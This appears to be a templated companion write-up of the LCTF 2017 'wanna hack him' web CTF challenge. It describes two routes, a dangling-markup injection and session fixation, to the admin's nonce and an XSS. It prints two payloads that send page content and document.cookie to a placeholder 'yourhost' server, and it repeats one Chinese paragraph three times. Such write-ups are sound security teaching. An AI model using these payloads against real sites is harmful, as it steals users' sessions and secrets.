# wanna hack him WP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F48FCAAAC2A15A83`
> Repository: LCTF/LCTF2017
> Original path: src/web/wanna-hack-him/wanna hack him-WP.md
> Source: https://github.com/LCTF/LCTF2017/blob/b29ea3d1e772f5ad164da7759358a2808a574f4e/src/web/wanna-hack-him/wanna%20hack%20him-WP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** LCTF 2017
**Difficulty:** 

## Description

利用dangling markup attack。传入一个未闭合的标签，来把后面内容通过请求直接发出去，因为bot的版本是Chrome60所以可以直接用一个比较常见的payload 这样因为标签里的src未闭合所以会把后面的html代码也当做src属性的一部分直到遇到下一个单引号，所以我们可以拿到管理员的nonce 拿到nonce后就是常规XSS操作了。

## Concept

利用dangling markup attack。传入一个未闭合的标签，来把后面内容通过请求直接发出去，因为bot的版本是Chrome60所以可以直接用一个比较常见的payload 这样因为标签里的src未闭合所以会把后面的html代码也当做src属性的一部分直到遇到下一个单引号，所以我们可以拿到管理员的nonce 拿到nonce后就是常规XSS操作了。

## Objective

Reproduce the documented solution for wanna hack him WP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 解法一
- 解法二

## Phases

### analysis: 解法一

利用dangling markup attack。传入一个未闭合的标签，来把后面内容通过请求直接发出去，因为bot的版本是Chrome60所以可以直接用一个比较常见的payload 这样因为标签里的src未闭合所以会把后面的html代码也当做src属性的一部分直到遇到下一个单引号，所以我们可以拿到管理员的nonce 拿到nonce后就是常规XSS操作了。

Documented artifact:
<img src='http://yourhost/?key=

### analysis: 解法二

因为这题的nonce是根据session生成的，所以我们可以用标签来Set-Cookie，把bot的PHPSESSID设置成我们的，这样bot的nonce就和我们的一样。可以通过preview.php拿到我们的nonce。 payload: 关注我blog接下来的详细分析: http://math1as.com/

Documented artifact:

(new Image()).src='http://yourhost/?cookie='+escape(document.cookie)

## Source

- Repository: `LCTF/LCTF2017`
- Path: `src/web/wanna-hack-him/wanna hack him-WP.md`
- Commit: `b29ea3d1e772f5ad164da7759358a2808a574f4e`
- URL: https://github.com/LCTF/LCTF2017/blob/b29ea3d1e772f5ad164da7759358a2808a574f4e/src/web/wanna-hack-him/wanna%20hack%20him-WP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
